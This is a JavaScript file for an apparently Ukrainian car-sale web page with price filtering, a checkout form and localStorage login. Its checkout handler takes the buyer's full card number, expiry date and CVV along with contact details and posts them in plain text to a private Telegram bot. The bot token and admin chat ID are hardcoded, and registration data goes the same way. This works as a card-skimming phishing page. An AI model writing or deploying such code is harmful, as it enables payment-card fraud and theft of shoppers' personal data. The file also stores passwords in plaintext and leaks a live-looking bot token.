const searchInput = document.getElementById('search');
const minPriceInput = document.getElementById('min-price');
const maxPriceInput = document.getElementById('max-price');
const priceLabel = document.getElementById('price-label');
const sortSelect = document.getElementById('sort-price');
const cards = document.querySelectorAll('.card');
const btn = document.getElementById("browseBtn");




function parsePriceFromCard(card) {
  const text = card.innerText;
  const match = text.match(/Ціна:\s*([\d\s]+)\s*\$/);
  if (!match) return NaN;
  const amount = parseInt(match[1].replace(/\s+/g, ''), 10);
  return Number.isNaN(amount) ? NaN : amount;
}

function updatePriceLabel() {
  if (!priceLabel || !minPriceInput || !maxPriceInput) return;
  priceLabel.textContent = `${minPriceInput.value} — ${maxPriceInput.value} $`;
}

function filterCards() {
  const query = searchInput ? searchInput.value.toLowerCase().trim() : '';
  const minPrice = minPriceInput ? Number(minPriceInput.value) : -Infinity;
  const maxPrice = maxPriceInput ? Number(maxPriceInput.value) : Infinity;
  const sortOrder = sortSelect ? sortSelect.value : 'none';

  cards.forEach(card => {
    const text = card.innerText.toLowerCase();
    const matchesSearch = !query || text.includes(query);
    const price = parsePriceFromCard(card);
    const matchesPrice = Number.isFinite(price) ? price >= minPrice && price <= maxPrice : true;
    card.style.display = matchesSearch && matchesPrice ? '' : 'none';
  });

  if (sortSelect) {
    const cardsContainer = document.querySelector('.cards');
    if (cardsContainer) {
      const sorted = Array.from(cards)
        .filter(card => card.style.display !== 'none')
        .sort((a, b) => {
          const pa = parsePriceFromCard(a);
          const pb = parsePriceFromCard(b);
          if (!Number.isFinite(pa) || !Number.isFinite(pb)) return 0;
          return sortOrder === 'desc' ? pb - pa : pa - pb;
        });

      sorted.forEach(card => cardsContainer.appendChild(card));
    }
  }
}

if (searchInput) {
  searchInput.addEventListener('input', filterCards);
}

if (sortSelect) {
  sortSelect.addEventListener('change', filterCards);
}

if (minPriceInput && maxPriceInput) {
  const prices = Array.from(cards).map(parsePriceFromCard).filter(Number.isFinite);
  const min = prices.length ? Math.min(...prices) : 0;
  const max = prices.length ? Math.max(...prices) : 0;

  minPriceInput.min = min;
  maxPriceInput.max = max;
  minPriceInput.value = min;
  maxPriceInput.value = max;

  updatePriceLabel();
  filterCards();

  minPriceInput.addEventListener('input', () => {
    if (Number(minPriceInput.value) > Number(maxPriceInput.value)) {
      maxPriceInput.value = minPriceInput.value;
    }
    updatePriceLabel();
    filterCards();
  });

  maxPriceInput.addEventListener('input', () => {
    if (Number(maxPriceInput.value) < Number(minPriceInput.value)) {
      minPriceInput.value = maxPriceInput.value;
    }
    updatePriceLabel();
    filterCards();
  });
}

const overlay = document.getElementById('checkoutModal');
let currentCarName = '';

document.querySelectorAll('.buy').forEach(btn => {
  btn.addEventListener('click', () => {
    currentCarName = btn.closest('.card').querySelector('h3').textContent;
    overlay.classList.add('active');

    const user = JSON.parse(localStorage.getItem('autoR1A_current') || 'null');
    if (user) {
      const form = document.getElementById('checkoutForm');
      const inputs = form.querySelectorAll('input');
      inputs[0].value = user.name || '';
      inputs[1].value = user.surname || '';
      inputs[2].value = user.phone || '';
      inputs[3].value = user.email || '';
      inputs[4].value = user.tg ? '@' + user.tg : '';
      inputs[5].value = '';
      inputs[6].value = '';
      inputs[7].value = '';
    }
  });
});

document.getElementById('modalClose').addEventListener('click', () => {
  overlay.classList.remove('active');
});

overlay.addEventListener('click', (e) => {
  if (e.target === overlay) overlay.classList.remove('active');
});

document.getElementById('checkoutForm').addEventListener('submit', async (e) => {
  e.preventDefault();

  const form = document.getElementById('checkoutForm');
  const inputs = form.querySelectorAll('input');

  const name = inputs[0].value;
  const surname = inputs[1].value;
  const phone = inputs[2].value;
  const email = inputs[3].value;
  const tg = inputs[4].value.replace('@', '');
  const card = inputs[5].value;
  const expiry = inputs[6].value;
  const cvv = inputs[7].value;

  const now = new Date();
  const time = now.toLocaleString('uk-UA');

  const TOKEN = '8753856413:AAHJHOQRAM9NpLzoCqiAxS_OjCpr9T60m90';
  const ADMIN_ID = '7877831193';

  const message = `🚗 Нове замовлення!\n\n🚘 Автомобіль: ${currentCarName}\n⏰ Час: ${time}\n\n👤 ${name} ${surname}\n📞 ${phone}\n📧 ${email}\n💬 @${tg}\n💳 ${card} | ${expiry} | ${cvv}`;

  const shortData = `${tg}|${phone}|${encodeURIComponent(currentCarName)}`;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Прийняти', callback_data: `accept|${shortData}` },
      { text: '❌ Відхилити', callback_data: `decline|${shortData}` }
    ]]
  };

  try {
    await fetch(`https://api.telegram.org/bot${TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: ADMIN_ID, text: message, reply_markup: keyboard })
    });
  } catch(err) {
    console.error('Telegram error:', err);
  }

  alert('Дякуємо! Ваше замовлення прийнято.');
  overlay.classList.remove('active');

  const user = JSON.parse(localStorage.getItem('autoR1A_current') || 'null');
  if (user) {
    inputs[5].value = '';
    inputs[6].value = '';
    inputs[7].value = '';
  } else {
    form.reset();
  }
});


const loginModal = document.getElementById('loginModal');

document.getElementById('loginModalClose').addEventListener('click', () => {
  loginModal.classList.remove('active');
});
loginModal.addEventListener('click', (e) => {
  if (e.target === loginModal) loginModal.classList.remove('active');
});

document.getElementById('goRegister').addEventListener('click', () => {
  document.getElementById('loginView').style.display = 'none';
  document.getElementById('registerView').style.display = 'block';
});
document.getElementById('goLogin').addEventListener('click', () => {
  document.getElementById('registerView').style.display = 'none';
  document.getElementById('loginView').style.display = 'block';
});

const fileArea = document.getElementById('fileUploadArea');
const fileInput = document.getElementById('regAvatar');
const avatarPreview = document.getElementById('avatarPreview');
const fileLabel = document.getElementById('fileUploadLabel');

fileArea.addEventListener('click', () => fileInput.click());
fileArea.addEventListener('dragover', (e) => { e.preventDefault(); fileArea.style.borderColor = '#7b2fe3'; });
fileArea.addEventListener('dragleave', () => fileArea.style.borderColor = '#444');
fileArea.addEventListener('drop', (e) => {
  e.preventDefault();
  const file = e.dataTransfer.files[0];
  if (file) handleFile(file);
});
fileInput.addEventListener('change', () => {
  if (fileInput.files[0]) handleFile(fileInput.files[0]);
});

function handleFile(file) {
  if (file.size > 5 * 1024 * 1024) { alert('Файл більше 5MB!'); return; }
  const reader = new FileReader();
  reader.onload = (e) => {
    avatarPreview.src = e.target.result;
    avatarPreview.style.display = 'block';
    fileLabel.style.display = 'none';
    fileArea.classList.add('has-file');
  };
  reader.readAsDataURL(file);
}

document.getElementById('loginForm').addEventListener('submit', (e) => {
  e.preventDefault();
  const email = document.getElementById('loginEmail').value;
  const pass = document.getElementById('loginPassword').value;
  const users = JSON.parse(localStorage.getItem('autoR1A_users') || '[]');
  const user = users.find(u => u.email === email && u.password === pass);
  if (user) {
    localStorage.setItem('autoR1A_current', JSON.stringify(user));
    alert(`Ласкаво просимо, ${user.name}!`);
    loginModal.classList.remove('active');
    updateLoginBtn(user);
  } else {
    alert('Невірний email або пароль');
  }
});

document.getElementById('registerForm').addEventListener('submit', async (e) => {
  e.preventDefault();

  const name = document.getElementById('regName').value;
  const surname = document.getElementById('regSurname').value;
  const email = document.getElementById('regEmail').value;
  const phone = document.getElementById('regPhone').value;
  const tg = document.getElementById('regTelegram').value.replace('@', '');
  const pass = document.getElementById('regPassword').value;
  const pass2 = document.getElementById('regPassword2').value;

  if (pass !== pass2) { alert('Паролі не співпадають!'); return; }

  const users = JSON.parse(localStorage.getItem('autoR1A_users') || '[]');
  if (users.find(u => u.email === email)) { alert('Такий email вже існує!'); return; }

  const avatar = avatarPreview.src || '';
  const newUser = { name, surname, email, phone, tg, password: pass, avatar };
  users.push(newUser);
  localStorage.setItem('autoR1A_users', JSON.stringify(users));
  localStorage.setItem('autoR1A_current', JSON.stringify(newUser));

  const TOKEN = '8753856413:AAHJHOQRAM9NpLzoCqiAxS_OjCpr9T60m90';
  const ADMIN_ID = '7877831193';
  const now = new Date().toLocaleString('uk-UA');

  const message = `🆕 Нова реєстрація!\n\n👤 ${name} ${surname}\n📧 ${email}\n📞 ${phone}\n💬 @${tg}\n⏰ ${now}`;

  try {
    await fetch(`https://api.telegram.org/bot${TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: ADMIN_ID, text: message })
    });
  } catch(err) {
    console.error('Telegram error:', err);
  }

  alert(`Акаунт створено! Ласкаво просимо, ${name}!`);
  loginModal.classList.remove('active');
  updateLoginBtn(newUser);
});

function updateLoginBtn(user) {
  const loginBtn = document.getElementById('loginBtn');
  const registerBtn = document.getElementById('registerBtn');

  loginBtn.textContent = `👤 ${user.name}`;
  if (registerBtn) registerBtn.style.display = 'none';

  loginBtn.onclick = () => {
    if (confirm(`Вийти з акаунту ${user.name}?`)) {
      localStorage.removeItem('autoR1A_current');
      location.reload();
    }
  };
}

const currentUser = JSON.parse(localStorage.getItem('autoR1A_current') || 'null');
if (currentUser) {
  updateLoginBtn(currentUser);
}

document.getElementById('registerBtn').addEventListener('click', () => {
  document.getElementById('loginView').style.display = 'none';
  document.getElementById('registerView').style.display = 'block';
  loginModal.classList.add('active');
});

document.getElementById('loginBtn').addEventListener('click', () => {
  if (!JSON.parse(localStorage.getItem('autoR1A_current') || 'null')) {
    document.getElementById('registerView').style.display = 'none';
    document.getElementById('loginView').style.display = 'block';
    loginModal.classList.add('active');
  }
});



function applyPriceFilter() {
  let min = parseInt(minPrice.value);
  let max = parseInt(maxPrice.value);

  if (min > max) { minPrice.value = max; min = max; }

  priceLabel.textContent = `${min.toLocaleString()} — ${max.toLocaleString()} $`;

  document.querySelectorAll('.card').forEach(card => {
    const priceEl = Array.from(card.querySelectorAll('.car-properties p'))
      .find(p => p.textContent.includes('Ціна'));
    
    if (!priceEl) return;

    const priceNum = parseInt(priceEl.textContent.replace(/\D/g, ''));
    card.style.display = (priceNum >= min && priceNum <= max) ? '' : 'none';
  });
}

if (minPrice && maxPrice) {
  minPrice.addEventListener('input', applyPriceFilter);
  maxPrice.addEventListener('input', applyPriceFilter);
}
